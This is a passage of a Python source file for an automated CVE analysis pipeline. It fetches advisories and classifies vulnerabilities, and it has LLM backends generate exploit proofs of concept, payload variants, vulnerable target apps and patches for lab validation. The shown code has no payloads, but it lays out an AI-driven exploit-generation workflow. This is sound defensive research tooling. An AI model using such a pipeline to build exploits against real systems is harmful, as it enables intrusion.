#!/usr/bin/env python3
"""
cve_pipeline.py — Automated CVE analysis orchestrator.

Chains four pipeline stages in sequence:
  1. Advisory Fetch   — pull GHSA / NVD structured data for a CVE
  2. Vuln Analysis    — classify class, unsafe patterns, fix diff
  3. Vuln Probe       — live PASS/FAIL test (SSRF, SQLi, XSS, CMDi, etc.)
  4. Report Assembly  — compile everything into a final PipelineReport

AI backend (auto-detected, no manual config needed):
  • Claude Code session  → uses `claude -p` CLI (no ANTHROPIC_API_KEY required)
  • Standalone with key  → uses pydantic-ai + Anthropic SDK directly
  • No AI available      → stages 1-4 run with text-only classification

Cache: .pipeline_cache/<CVE-ID>/<stage>.json  (TTL configurable, default 24 h)

Usage:
    python cve_pipeline.py CVE-2026-33626
    python cve_pipeline.py GHSA-6w67-hwm5-92mq
    python cve_pipeline.py CVE-2026-33626 --lab-url http://127.0.0.1:8000
    python cve_pipeline.py CVE-2026-33626 --format json --out report.json
    python cve_pipeline.py CVE-2026-33626 --no-probe --no-cache
"""

from __future__ import annotations

import argparse
import asyncio
import difflib
import io
import json
import logging
import os
import re
import subprocess
import sys
import time
import traceback
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Any
from uuid import uuid4

def _fix_stdout() -> None:
    if sys.platform == "win32" and hasattr(sys.stdout, "buffer"):
        sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding="utf-8", errors="replace")

# ── pydantic-ai (optional — used only when ANTHROPIC_API_KEY is set) ─────────
try:
    from pydantic_ai import Agent, RunContext
    from pydantic_ai.models.anthropic import AnthropicModel
    _PYDANTIC_AI = True
except ImportError:
    _PYDANTIC_AI = False
    # Define a minimal RunContext stub so tool function signatures stay valid
    class RunContext:           # type: ignore[no-redef]
        def __init__(self, deps: Any) -> None:
            self.deps = deps


class _DirectCtx:
    """
    Lightweight stand-in for pydantic_ai.RunContext used in direct (no-agent)
    pipeline mode. Provides the same `.deps` attribute the tool functions expect.
    """
    def __init__(self, deps: "PipelineDeps") -> None:
        self.deps = deps

from pydantic import BaseModel, Field
import requests

# ── local pipeline components ────────────────────────────────────────────────
_HERE = Path(__file__).parent
sys.path.insert(0, str(_HERE))
sys.path.insert(0, str(_HERE / "ssrf_lab"))

try:
    import ghsa_extractor as _extractor
except ImportError:
    _extractor = None   # advisory fetch falls back to raw HTTP

try:
    import security_diff_auditor as _auditor
except ImportError:
    _auditor = None     # diff analysis skipped when unavailable

try:
    from ssrf_lab import ssrf_probe as _probe
    from ssrf_lab.ssrf_probe import CallbackServer, LabClient, probe_mode
except (ImportError, ModuleNotFoundError):
    _probe = None       # SSRF probe skipped when unavailable

# ─────────────────────────────────────────────────────────────────────────────
# Logging
# ─────────────────────────────────────────────────────────────────────────────

_LOG_FMT = "%(asctime)s  %(levelname)-7s  %(name)s — %(message)s"
# basicConfig() itself is deferred to main() below, not called here at
# import time: this module is also imported as a library (by
# cve_watcher.py, provtrail_bridge.py, tests), and configuring the ROOT
# logger's handlers as a side effect of import is a standard anti-
# pattern - found (while adding tests) to corrupt pytest's own
# stdout/stderr capture via logging's atexit shutdown hook closing a
# stream pytest still owned, which is why no test here ever imported
# this module directly before now. getLogger() itself is safe at import
# time; only basicConfig()'s handler attachment is not.
log = logging.getLogger("cve_pipeline")


# ─────────────────────────────────────────────────────────────────────────────
# File-based cache
# ─────────────────────────────────────────────────────────────────────────────

class FileCache:
    """
    Simple JSON file cache keyed by (cve_id, stage_name).
    Each entry stores the payload plus a `cached_at` ISO timestamp.
    """

    def __init__(self, root: Path, ttl_seconds: int = 86_400) -> None:
        self.root        = root
        self.ttl_seconds = ttl_seconds
        root.mkdir(parents=True, exist_ok=True)

    def _path(self, cve_id: str, stage: str) -> Path:
        safe = re.sub(r"[^A-Za-z0-9._-]", "_", cve_id)
        d = self.root / safe
        d.mkdir(parents=True, exist_ok=True)
        return d / f"{stage}.json"

    def get(self, cve_id: str, stage: str) -> dict | None:
        p = self._path(cve_id, stage)
        if not p.exists():
            return None
        try:
            data = json.loads(p.read_text(encoding="utf-8"))
        except (json.JSONDecodeError, OSError):
            return None
        cached_at = data.get("_cached_at", 0)
        age = time.time() - cached_at
        if age > self.ttl_seconds:
            log.debug("Cache expired for %s/%s (age=%.0fs)", cve_id, stage, age)
            return None
        log.info("Cache hit  %-12s  stage=%s  age=%.0fs", cve_id, stage, age)
        return data.get("payload")

    def put(self, cve_id: str, stage: str, payload: dict) -> None:
        p = self._path(cve_id, stage)
        envelope = {"_cached_at": time.time(), "payload": payload}
        p.write_text(json.dumps(envelope, indent=2, ensure_ascii=False), encoding="utf-8")
        log.debug("Cached     %-12s  stage=%s  → %s", cve_id, stage, p)

    def invalidate(self, cve_id: str, stage: str) -> None:
        p = self._path(cve_id, stage)
        if p.exists():
            p.unlink()
            log.info("Invalidated cache for %s/%s", cve_id, stage)


# ─────────────────────────────────────────────────────────────────────────────
# Pydantic output models
# ─────────────────────────────────────────────────────────────────────────────

class AdvisoryResult(BaseModel):
    ghsa_id:           str | None = None
    cve_id:            str | None = None
    package_name:      str | None = None
    ecosystem:         str | None = None
    severity:          str | None = None
    cvss_score:        float | None = None
    affected_versions: list[str]  = Field(default_factory=list)
    patched_versions:  list[str]  = Field(default_factory=list)
    file_locations:    list[dict] = Field(default_factory=list)
    root_cause:        str | None = None
    references:        list[str]  = Field(default_factory=list)
    raw_description:   str | None = None


class VulnAnalysisResult(BaseModel):
    vulnerability_class: str = "UNKNOWN"
    cwe:                 str = "N/A"
    confidence:          str = "LOW"
    unsafe_patterns:     list[dict] = Field(default_factory=list)
    changed_functions:   list[str]  = Field(default_factory=list)
    fix_summary:         str = ""
    trigger_conditions:  str = ""
    diff_summary:        dict = Field(default_factory=dict)


class SSRFProbeResult(BaseModel):
    ran:                bool        = False
    skip_reason:        str | None  = None
    probe_type:         str         = ""
    vulnerable_verdict: str | None  = None
    patched_verdict:    str | None  = None
    vulnerable_detail:  str | None  = None
    patched_detail:     str | None  = None
    ssrf_confirmed:     bool        = False
    callback_port:      int | None  = None
    elapsed_s:          float | None = None
    poc_payload:        str         = ""
    curl_commands:      list[str]   = Field(default_factory=list)
    bypass_results:     list[dict]  = Field(default_factory=list)


class ExploitArtifacts(BaseModel):
    """Stage 3.5 — generated exploit PoC + minimal vulnerable target app."""
    generated:       bool = False
    skip_reason:     str  = ""
    poc_path:        str  = ""   # absolute path to poc.py
    target_app_path: str  = ""   # absolute path to target_app.py
    vuln_class:      str  = ""
    poc_summary:     str  = ""   # one-line description of what the PoC does
    iterations:      int  = 1    # generation attempt number (v0, v1, …)
    # Gate 1 of the live-LLM plan: record how poc.py/target_app.py were actually
    # produced, so a template fallback that silently masked a failed live attempt
    # becomes a measured outcome instead of an invisible footnote. One of:
    # "llm_live_success" (both files from a live model), "llm_live_failed" (a
    # model was available but did not produce both — templates filled in),
    # "template" (no model available), or "" when generation did not run.
    generation_outcome: str = ""
    # Provenance of the live-model attempt, required by the benchmark protocol
    # ("record ... model ID ... in every report"): which backend answered and
    # the exact model tag. Empty when no live model was used.
    generation_backend: str = ""   # "claude" | "ollama" | "none"
    generation_model:   str = ""   # e.g. "qwen2.5-coder:7b" or "claude-cli"
    # Real, measured cost of the generation call: run time, input/output
    # tokens, and $ cost, per CVE, as requested — not an estimate.  Ollama
    # supplies real token counts + duration from its own API response;
    # Claude CLI text output exposes neither, so those fields stay None
    # (unknown) rather than a fabricated number. cost_usd is 0.0 for local
    # Ollama (real — no billing), None when unknown (Claude CLI) or unset.
    generation_duration_s:    float | None = None
    generation_input_tokens:  int   | None = None
    generation_output_tokens: int   | None = None
    generation_cost_usd:      float | None = None
    # Same, for Stage 3.8's patch-generation call (a second, separate
    # live-model call; not the same measurement as generation_* above).
    patch_gen_duration_s:     float | None = None
    patch_gen_input_tokens:   int   | None = None
    patch_gen_output_tokens:  int   | None = None
    patch_gen_cost_usd:       float | None = None
    # Alternate attack payloads for the same vulnerability class (distinct
    # from the one baked into exploit()'s default), so Stage 3.8 can test a
    # patch against more than the single payload the original PoC happens
    # to use. A patch that only blocklists that one literal payload would
    # otherwise pass validation while remaining trivially bypassable by any
    # other payload for the same flaw - this is the check that catches that.
    payload_variants: list[str] = Field(default_factory=list)
    # Stage 3.6 — did the generated artifact actually get RUN, and did it
    # actually reproduce the bug? Before this, an artifact could sit on disk
    # forever with nobody (human or pipeline) ever confirming it worked -
    # "generated" and "confirmed" were being treated as the same thing when
    # they are not.
    executed:              bool        = False
    execution_skip_reason: str         = ""
    exit_code:              int | None = None
    dynamically_confirmed:  bool | None = None   # True only if the PoC actually exploited it
    execution_log:          str        = ""
    # Stage 3.7 - self-improvement: each failed-then-revised attempt, in
    # order, so the report shows not just the final outcome but *how* it
    # got there (or didn't).
    refinement_history: list[dict] = Field(default_factory=list)
    # Stage 3.8 - patch generation & validation. `patch_validated` is only
    # ever True after the original exploit is re-run against the patched
    # target and confirmed to now FAIL while /health still passes - never
    # set from the LLM's own claim about its patch.
    patch_attempted:      bool       = False
    patch_skip_reason:    str        = ""
    patched_target_path:  str        = ""
    patch_summary:        str        = ""   # one-line description of the fix
    patch_validated:      bool | None = None
    patch_validation_log: str        = ""
    # Corrected validator (2026-09-25): `patch_validated` above cannot tell
    # a deliberate rejection apart from an unrelated crash in the patched
    # route (the round-5 CVE-2026-78683 false acceptance - a missing `io`
    # import crashed the handler for every request, which still satisfied
    # the old exploit-fails+health-passes check). These three fields are
    # purely additive: `patch_validated` keeps its original meaning and old
    # reports are unaffected. `patch_verdict` is the report-facing summary.
    patch_exploit_blocked:    bool | None = None  # exploit failed WITHOUT crashing the route
    patch_function_preserved: bool | None = None  # a benign request to the same route still works
    patch_benign_probe_log:   str         = ""
    # Additive, stricter signal alongside patch_function_preserved above
    # (2026-10-13): crash-absence alone cannot tell a working route apart
    # from one that was deleted and now cleanly returns 404/401/403/etc -
    # an independent review found this exact gap. Parsed from the benign
    # probe's own werkzeug access-log line, not from the reused PoC
    # script's class-specific success marker (which a generic benign
    # payload never triggers by design). Purely additive: does not change
    # patch_function_preserved, patch_validated, or patch_verdict, so
    # every already-reported result under those fields' original meaning
    # is unaffected.
    patch_benign_probe_status_code:  int  | None = None
    patch_function_preserved_strict: bool | None = None
    # One of: "heuristic_fix_screened", "regression_broke_route",
    # "inconclusive_crash", "not_blocked", or "" if patch generation/
    # validation never ran. Was "confirmed_fix" until 2026-10-13: renamed
    # because this verdict is the crash-absence heuristic above, not a
    # vulnerability-class-specific expected-response check - "confirmed"
    # overstated what was actually established. This renames the LABEL
    # only, not the underlying check, so it does not change what any
    # already-reported run's patch_validation_log or patch_* booleans
    # mean; historical reports already on disk still legitimately say
    # "confirmed_fix" under the meaning that string had when they were
    # written. "confirmed_fix" remains reserved for separately content-
    # verified cases (the real-upstream and reassessment paths), which
    # use their own independent verdict fields, not this one.
    patch_verdict: str = ""


class PipelineReport(BaseModel):
    """Final structured report — this is what the agent must produce."""

    pipeline_id:       str
    cve_id:            str
    generated_at:      str
    stages_completed:  list[str]  = Field(default_factory=list)
    stages_failed:     list[str]  = Field(default_factory=list)

    advisory:          AdvisoryResult     | None = None
    analysis:          VulnAnalysisResult | None = None
    ssrf_probe:        SSRFProbeResult    | None = None
    exploit_artifacts: ExploitArtifacts   | None = None

    overall_risk:      str = "UNKNOWN"   # CRITICAL | HIGH | MEDIUM | LOW | UNKNOWN
    summary:           str = ""
    recommendations:   list[str] = Field(default_factory=list)
    errors:            list[str] = Field(default_factory=list)
    # Wall-clock seconds for the whole run (PipelineDeps.t_start was always
    # tracked via elapsed() but never surfaced on the report until now -
    # src/metrics.py reads this for its per-CVE timing numbers).
    elapsed_s:         float = 0.0
    # Real, measured totals across every live-model call this run made
    # (currently Stage 3.5 generation + Stage 3.8 patch generation - the sum
    # of ExploitArtifacts' generation_*/patch_gen_* fields), kept as a stored
    # field rather than something every report reader must re-derive.
    # duration/token totals are None only when NO live-model call happened
    # at all (pure template run); a 0.0 cost is real (local Ollama), not
    # "unknown".
    total_llm_duration_s:     float | None = None
    total_llm_input_tokens:   int   | None = None
    total_llm_output_tokens:  int   | None = None
    total_llm_cost_usd:       float | None = None


# ─────────────────────────────────────────────────────────────────────────────
# Dependency injection container
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class PipelineDeps:
    cve_id:       str
    pipeline_id:  str
    cache:        FileCache
    lab_url:      str
    skip_probe:   bool
    no_cache:     bool
    # Scopes this run's generated artifacts (Stage 3.5/3.8 output) under
    # reports/<run_id>/<cve_id>/ instead of the bare reports/<cve_id>/.
    # Empty (default) preserves the exact original single-run path, so the
    # canonical main-catalogue reports this project already cites are
    # unaffected. Set this whenever more than one run for the same CVE
    # might execute against the same --cache-dir (e.g. a multi-model
    # comparison) - found live on 2026-09-25/26: without it, every run
    # shared one path and silently overwrote the previous run's own
    # generated target/patch, destroying 30 of 36 hosted-model comparison
    # artifacts before they could be reassessed.
    run_id:       str          = ""
    errors:       list[str]    = field(default_factory=list)
    completed:    list[str]    = field(default_factory=list)
    failed:       list[str]    = field(default_factory=list)
    t_start:      float        = field(default_factory=time.monotonic)

    def elapsed(self) -> float:
        return round(time.monotonic() - self.t_start, 2)

    def record_error(self, stage: str, exc: Exception) -> None:
        msg = f"[{stage}] {type(exc).__name__}: {exc}"
        self.errors.append(msg)
        self.failed.append(stage)
        log.error(msg)


# ─────────────────────────────────────────────────────────────────────────────
# Claude Code CLI helper  (no ANTHROPIC_API_KEY needed)
# ─────────────────────────────────────────────────────────────────────────────

def _call_claude(prompt: str, timeout: int = 120) -> str:
    """
    Call `claude -p` using Claude Code's own authentication.
    No ANTHROPIC_API_KEY required — works transparently inside Claude Code sessions.
    Falls back gracefully if claude CLI is not available.
    """
    return _call_claude_metered(prompt, timeout).text


# Optional model override for the Claude CLI backend, for the 2026-09-25
# multi-model comparison (Haiku/Sonnet/Opus point releases). Empty = whatever
# `claude -p` defaults to on its own (mirrors the OLLAMA_MODEL env-var
# pattern above). `--output-format json` (not `text`) is required to read
# this back: it's the only output mode that exposes `total_cost_usd` and a
# real `usage.input_tokens`/`output_tokens` breakdown - confirmed live via
# `claude -p ... --output-format json`, which returns both, vs. `text`
# mode's bare stdout with no usage data at all (the reason cost/tokens were
# `None` for every Claude-CLI entry before this change).
_CLAUDE_MODEL = os.environ.get("CLAUDE_MODEL", "")
# Optional timeout floor (seconds) for the Claude CLI leg of _call_live_model,
# see the comment at its call site. Empty/unset = no change to any caller's
# own timeout.
_CLAUDE_TIMEOUT_OVERRIDE = int(os.environ.get("CLAUDE_TIMEOUT_S", "0")) or None

# Explicit, testable guard against any accidental paid-backend call, added
# after a 2026-09-26 smoke test cost ~$6.88 more than intended: an attempt
# to force the free Ollama backend by hiding `claude` from PATH silently
# failed (the CLI stayed reachable through another resolution path on
# Windows), and nothing in this pipeline would have refused the call or even
# flagged it as unexpectedly expensive. Setting NO_PAID_BACKEND=1 makes any
# call to the real Claude CLI (never Ollama, which is local and free) raise
# immediately, loudly, before any subprocess or network call is attempted -
# not a silent fallback. Used for phases of work (e.g. the free5GC runtime
# validation harness) that must never touch a paid backend at all.
NO_PAID_BACKEND = os.environ.get("NO_PAID_BACKEND", "") not in ("", "0", "false", "False")


def _call_claude_metered(prompt: str, timeout: int = 120) -> "LiveModelResult":
    """Same as _call_claude, but also measures real wall-clock duration and,
    via --output-format json, this call's real cost/token usage as reported
    by the CLI itself - not estimated."""
    if NO_PAID_BACKEND:
        raise RuntimeError(
            "NO_PAID_BACKEND is set - refusing to call the real Claude CLI "
            "(a paid backend). Unset NO_PAID_BACKEND to allow this call."
        )
    t0 = time.monotonic()
    # --tools "" / --permission-prompts none: this pipeline wants a single
    # stateless text completion, never an agentic session with file/bash
    # access. Found live during the 2026-09-25 multi-model comparison:
    # without these, claude-opus-4-7/4-8 sometimes attempted to use their
    # Write tool on a generation prompt, hit an unanswerable permission
    # prompt in this non-interactive context, and either stalled for
    # minutes before falling back to inline text, or failed fast with no
    # output at all - neither is what any caller of this function wants.
    # --no-session-persistence: prevents cross-call session-state bleed;
    # confirmed live that a call could reference an unrelated "prior
    # session summary" without it, which has no place in a one-shot
    # generation call.
    cmd = ["claude", "-p", prompt, "--output-format", "json",
           "--tools", "", "--permission-prompts", "none",
           "--no-session-persistence"]
    if _CLAUDE_MODEL:
        cmd += ["--model", _CLAUDE_MODEL]
    model_label = _CLAUDE_MODEL or "claude-cli-default"
    try:
        # encoding="utf-8" is required on Windows: capture_output=True with
        # text=True (no explicit encoding) decodes with the system codepage
        # (cp1252 here), which raises UnicodeDecodeError and silently drops
        # the whole response the moment the JSON contains any non-cp1252
        # byte (e.g. a smart quote or emoji in the model's own output) -
        # found live: a real claude -p JSON response crashed the subprocess
        # reader thread and this call fell through to the except-Exception
        # branch below, returning an empty result with the actual error
        # never surfaced anywhere above debug level.
        result = subprocess.run(cmd, capture_output=True, text=True,
                                 encoding="utf-8", errors="replace", timeout=timeout)
        elapsed = round(time.monotonic() - t0, 3)
        if result.returncode == 0 and result.stdout.strip():
            try:
                data = json.loads(result.stdout)
            except json.JSONDecodeError:
                log.debug("claude -p JSON parse failed: %s", result.stdout[:200])
                return LiveModelResult("", "claude", model_label, elapsed, None, None, None)
            usage = data.get("usage") or {}
            cost  = data.get("total_cost_usd")
            text  = (data.get("result") or "").strip()
            if data.get("is_error"):
                log.debug("claude -p API error (status %s): %s",
                          data.get("api_error_status"), text[:200])
                return LiveModelResult("", "claude", model_label, elapsed,
                                        usage.get("input_tokens"), usage.get("output_tokens"), cost)
            return LiveModelResult(text, "claude", model_label, elapsed,
                                    usage.get("input_tokens"), usage.get("output_tokens"), cost)
        log.debug("claude -p non-zero exit: %s", result.stderr[:200])
        return LiveModelResult("", "claude", model_label, elapsed, None, None, None)
    except FileNotFoundError:
        log.debug("claude CLI not found — AI enhancement skipped")
    except subprocess.TimeoutExpired:
        log.debug("claude -p timed out after %ds", timeout)
    except Exception as exc:
        log.debug("claude -p error: %s", exc)
    return LiveModelResult("", "claude", model_label, round(time.monotonic() - t0, 3), None, None, None)


def _claude_available() -> bool:
    """Return True if the `claude` CLI is reachable."""
    try:
        r = subprocess.run(["claude", "--version"],
                           capture_output=True, timeout=5)
        return r.returncode == 0
    except Exception:
        return False


# ─────────────────────────────────────────────────────────────────────────────
# Local model adapter (Ollama)  — provider-agnostic live-model path
# ─────────────────────────────────────────────────────────────────────────────
# Live-LLM plan step 2: a second backend alongside the Claude CLI, so the live
# generation path (Stage 3.5/3.7/3.8) also works with a local model and no API
# key. Configure with OLLAMA_HOST / OLLAMA_MODEL; if neither backend is present
# the pipeline still falls back to templates (recorded via generation_outcome).

_OLLAMA_HOST  = os.environ.get("OLLAMA_HOST",  "http://127.0.0.1:11434")
# "localhost" is deliberately NOT the default: this machine has two separate
# services listening on port 11434 - the real ollama.exe on IPv4
# 127.0.0.1:11434 (this project's pulled models) and an unrelated process on
# IPv6 [::1]:11434 with a completely different model set. "localhost"
# resolves ambiguously between the two depending on the resolver, which
# silently made _ollama_available() flip True/False call to call - found
# live via `netstat -ano | grep 11434` after inconsistent results, not
# guessed. Always hit 127.0.0.1 explicitly.
_OLLAMA_MODEL = os.environ.get("OLLAMA_MODEL", "qwen2.5-coder:7b")
# Pinned for reproducibility: round 1 vs round 2 of the live-LLM catalog run
# (2026-09-23) were not a clean comparison because nothing fixed the model's
# sampling - the same CVE, same prompt, flipped confirmed/unconfirmed between
# runs. temperature=0 + a fixed seed makes repeat runs comparable; override
# via env if a study specifically wants sampling variance.
_OLLAMA_SEED        = int(os.environ.get("OLLAMA_SEED", "42"))
_OLLAMA_TEMPERATURE = float(os.environ.get("OLLAMA_TEMPERATURE", "0"))


@dataclass
class LiveModelResult:
    """One live-model call's completion plus its real, measured cost —
    per the benchmark protocol's ask to record run time / tokens / cost for
    every CVE, not an estimate. Ollama's own API response carries exact
    prompt_eval_count/eval_count/duration fields, used directly here, not
    guessed. Claude CLI text output exposes no usage data, so its token/cost
    fields are left None (genuinely unknown) rather than fabricated."""
    text:           str
    backend:        str            # "claude" | "ollama" | "none"
    model:          str
    duration_s:     float | None
    input_tokens:   int   | None
    output_tokens:  int   | None
    cost_usd:       float | None   # 0.0 for local Ollama (real, no billing); None = unknown


def _ollama_available() -> bool:
    """Return True if a local Ollama server is reachable and has the model."""
    try:
        r = requests.get(f"{_OLLAMA_HOST}/api/tags", timeout=3)
        if r.status_code != 200:
            return False
        want = _OLLAMA_MODEL.split(":")[0]
        return any((m.get("name") or "").split(":")[0] == want
                   for m in r.json().get("models", []))
    except Exception:
        return False


def _call_ollama(prompt: str, timeout: int = 180) -> str:
    """Call the local Ollama server. Returns completion text, or '' on failure."""
    return _call_ollama_metered(prompt, timeout).text


def _call_ollama_metered(prompt: str, timeout: int = 180) -> LiveModelResult:
    """Same as _call_ollama, but also captures Ollama's own real per-call
    metrics (prompt_eval_count/eval_count/total_duration) straight from its
    API response — not estimated. Local inference has no API bill, so
    cost_usd is a real 0.0, not an unknown."""
    t0 = time.monotonic()
    try:
        r = requests.post(
            f"{_OLLAMA_HOST}/api/generate",
            json={
                "model": _OLLAMA_MODEL, "prompt": prompt, "stream": False,
                "options": {"temperature": _OLLAMA_TEMPERATURE, "seed": _OLLAMA_SEED},
            },
            timeout=timeout,
        )
        elapsed = round(time.monotonic() - t0, 3)
        if r.status_code == 200:
            body = r.json()
            text = (body.get("response") or "").strip()
            # Ollama reports durations in nanoseconds; prefer its own
            # total_duration over our wall-clock timer when present.
            duration_s = round(body["total_duration"] / 1e9, 3) if "total_duration" in body else elapsed
            return LiveModelResult(
                text, "ollama", _OLLAMA_MODEL, duration_s,
                body.get("prompt_eval_count"), body.get("eval_count"), 0.0,
            )
        log.debug("ollama non-200: %s", r.status_code)
        return LiveModelResult("", "ollama", _OLLAMA_MODEL, elapsed, None, None, 0.0)
    except Exception as exc:
        log.debug("ollama error: %s", exc)
    return LiveModelResult("", "ollama", _OLLAMA_MODEL, round(time.monotonic() - t0, 3), None, None, 0.0)


def _live_model_available() -> bool:
    """True if any live code-model backend is usable (Claude CLI or local Ollama)."""
    return _claude_available() or _ollama_available()


def _call_live_model(prompt: str, timeout: int = 180) -> LiveModelResult:
    """Call the best available live model: Claude CLI first, then local Ollama.
    Returns a LiveModelResult carrying the real duration/tokens/cost of
    whichever backend actually answered.

    If CLAUDE_MODEL is explicitly set (the caller wants a SPECIFIC Claude
    model, e.g. for a cross-model comparison run), a failed Claude call is
    surfaced as a visible WARNING and returned as-is - it does NOT silently
    fall through to Ollama, which would substitute a completely different
    backend under the requested model's own label with nothing anywhere
    flagging the swap. This is a real, twice-observed failure mode on
    2026-09-25 alone: an expired `claude` CLI OAuth session, and separately
    a real API rate-limit hit mid comparison-sweep, both silently produced
    Ollama results mislabeled as Claude Code / a specific Claude model,
    caught only by manually auditing `generation_backend` after the fact.
    Without CLAUDE_MODEL set (ordinary pipeline use, no specific model
    requested), the original best-effort fallback is kept, but now logged
    as a visible WARNING instead of silent debug."""
    if _claude_available():
        # Optional per-call timeout floor for the Claude CLI leg only, for
        # the 2026-09-25 multi-model comparison: found live that
        # claude-opus-4-7/4-8 genuinely take longer than this pipeline's
        # hardcoded 180s on realistic exploit-generation-scale prompts
        # (confirmed: a representative ~7KB prompt took 234s on opus-4-8,
        # not stuck/hanging - just slower). Without this, those two models
        # always hit subprocess.TimeoutExpired and silently fall back to
        # the built-in template, which isn't a fair per-model comparison.
        # Unset (default) leaves every call's own timeout unchanged.
        effective_timeout = max(timeout, _CLAUDE_TIMEOUT_OVERRIDE) if _CLAUDE_TIMEOUT_OVERRIDE else timeout
        result = _call_claude_metered(prompt, effective_timeout)
        if result.text:
            return result
        if _CLAUDE_MODEL:
            log.warning(
                "claude -p --model %s returned no usable output - NOT "
                "falling back to Ollama because a specific model was "
                "explicitly requested via CLAUDE_MODEL. Run `claude -p "
                "... --model %s --output-format json` directly to see the "
                "real error (auth, rate limit, invalid model, etc).",
                _CLAUDE_MODEL, _CLAUDE_MODEL,
            )
            return result
        log.warning("claude -p returned no usable output - falling back to Ollama")
    if _ollama_available():
        return _call_ollama_metered(prompt, timeout)
    return LiveModelResult("", "none", "", None, None, None, None)


_NEXT_MARKER_RE = re.compile(r"===[A-Z_]+===")


def _extract_marker(text: str, start: str, end: str) -> str:
    """Pull the text between two literal markers out of an LLM response -
    shared by Stage 3.5's generation prompt, Stage 3.7's revision prompt,
    and Stage 3.8's patch prompt, all of which use the same
    ===X_START===/===X_END=== contract. Some models (found live:
    mistral:7b's patch response) emit the section's content and go
    straight to the NEXT section's start marker without ever emitting the
    literal end marker - a real response, not a truncated one, that a
    strict index(end) lookup silently discards as empty. When the exact
    end marker is missing, fall back to the next ===X_Y===-shaped marker
    in the text as an implicit boundary, rather than losing the content
    entirely."""
    try:
        s = text.index(start) + len(start)
    except ValueError:
        return ""
    try:
        e = text.index(end, s)
    except ValueError:
        m = _NEXT_MARKER_RE.search(text, s)
        e = m.start() if m else len(text)
    return _strip_markdown_fence(text[s:e].strip())


def _strip_markdown_fence(code: str) -> str:
    """Defensively strip a wrapping ```lang ... ``` fence a model puts inside
    the markers despite being told not to (found live: Stage 3.8's patch
    prompt shows the original code AS a fenced block for context, which
    primes some models to fence their own output the same way - "no
    markdown fences" in the prompt alone isn't reliably followed)."""
    stripped = re.sub(r"^```[a-zA-Z0-9]*\n", "", code)
    stripped = re.sub(r"\n```$", "", stripped)
    return stripped.strip()


def _clean_payload_variants(raw: str) -> list[str]:
    """Parse the ===PAYLOADS=== section into real payload strings. Two real
    extraction-quality bugs found live (2026-09-23) and fixed defensively
    here rather than trusted away:
    (1) a model echoing the prompt's own placeholder instruction back as a
        "payload" instead of replacing it - dropped by rejecting any line
        that is entirely wrapped in parentheses (the placeholder's own
        format), since a real attack payload is never shaped that way;
    (2) a model wrapping each payload in a single backtick per line
        (`payload`) despite the prompt saying plain text - stripped."""
    whole = raw.strip()
    if whole.startswith("(") and whole.endswith(")"):
        # The entire block is one parenthetical - almost certainly the
        # model echoing the prompt's own multi-line placeholder text back
        # verbatim rather than replacing it, not real payloads split across
        # lines (found live: this specific shape, not a per-line case).
        return []
    variants = []
    for ln in raw.splitlines():
        ln = ln.strip()
        if not ln:
            continue
        if ln.startswith("(") and ln.endswith(")"):
            continue  # echoed placeholder instruction, not a real payload
        if ln.startswith("`") and ln.endswith("`") and len(ln) >= 2:
            ln = ln[1:-1].strip()
        if ln:
            variants.append(ln)
    return variants


# ─────────────────────────────────────────────────────────────────────────────
# pydantic-ai agent
# ─────────────────────────────────────────────────────────────────────────────

_SYSTEM_PROMPT = """
You are a CVE analysis pipeline orchestrator for a defensive security team.
You work with ANY CVE — not just SSRF. The pipeline handles all vulnerability
classes: SSRF, SQLi, XSS, path traversal, command injection, deserialization, etc.

Your job is to analyse a CVE by calling the four available tools **in order**:
  1. fetch_advisory        — retrieve structured advisory data (GHSA / NVD)
  2. analyze_vulnerability — classify the vuln class, fetch real code diff if
                             a GitHub commit reference exists in the advisory
  3. run_vuln_probe        — run the appropriate probe for the detected vuln class
  4. compile_report        — assemble everything into the final PipelineReport

Rules:
- Always call fetch_advisory first with the CVE or GHSA ID provided.
- Always call analyze_vulnerability after fetch_advisory, regardless of result.
- Always call run_vuln_probe with the vulnerability_class from Step 2.
  Pass code_before and code_after from the analysis diff_summary if available.
  The probe automatically dispatches to the right test:
    SSRF              → live callback probe against the lab server
    SQL Injection     → parameterised vs raw query analysis
    OS Command Inject → shell=True / os.system pattern detection
    Path Traversal    → sandbox escape test
    XSS               → unescaped output sink detection
    Deserialization   → pickle/yaml.load pattern detection
    Others            → static analysis + PoC payload generation
- Always call compile_report last.
- Never invent data not returned by a tool. Use null for unknown fields.
- For overall_risk: map CVSS ≥9 → CRITICAL, ≥7 → HIGH, ≥4 → MEDIUM, else LOW.
- The pipeline is generic — it works for any CVE from any ecosystem.
""".strip()

def _make_agent(api_key: str) -> "Agent[PipelineDeps, PipelineReport]":
    """
    Build the pydantic-ai agent at runtime (deferred so the API key exists).
    Tool functions are defined at module level and registered here.
    """
    from pydantic_ai.providers.anthropic import AnthropicProvider
    provider = AnthropicProvider(api_key=api_key)
    model    = AnthropicModel("claude-sonnet-4-6", provider=provider)
    agent: Agent[PipelineDeps, PipelineReport] = Agent(
        model         = model,
        deps_type     = PipelineDeps,
        result_type   = PipelineReport,
        system_prompt = _SYSTEM_PROMPT,
    )
    # Register tools programmatically (avoids module-level agent construction)
    agent.tool(fetch_advisory)
    agent.tool(analyze_vulnerability)
    agent.tool(run_vuln_probe)
    agent.tool(compile_report)
    return agent


# ─────────────────────────────────────────────────────────────────────────────
# Tool 1 — Advisory fetch
# ─────────────────────────────────────────────────────────────────────────────


def fetch_advisory(ctx: RunContext[PipelineDeps], cve_or_ghsa_id: str) -> dict:
    """
    Fetch structured advisory data from the GitHub Advisory Database or NVD.
    Returns an AdvisoryResult-shaped dict. Caches result for 24 h.
    """
    deps  = ctx.deps
    stage = "1_advisory"
    cve_id = deps.cve_id

    if not deps.no_cache:
        cached = deps.cache.get(cve_id, stage)
        if cached:
            deps.completed.append(stage)
            return cached

    log.info("[Stage 1] Fetching advisory for %s …", cve_or_ghsa_id)

    result: dict = {}
    try:
        gh_token = os.environ.get("GITHUB_TOKEN", "")

        # ── GitHub Advisory path ──────────────────────────────────────────
        if _extractor and re.match(r"GHSA-", cve_or_ghsa_id, re.I):
            ghsa_id = cve_or_ghsa_id.upper()
            # Prefer REST API (structured JSON, richer data, no HTML parsing)
            # Falls back to HTML scraper if API returns 404 or token is absent
            if gh_token:
                try:
                    raw = _extractor.fetch_global_advisory(ghsa_id, token=gh_token)
                    log.info("[Stage 1] Advisory fetched via GitHub REST API")
                except Exception as api_exc:
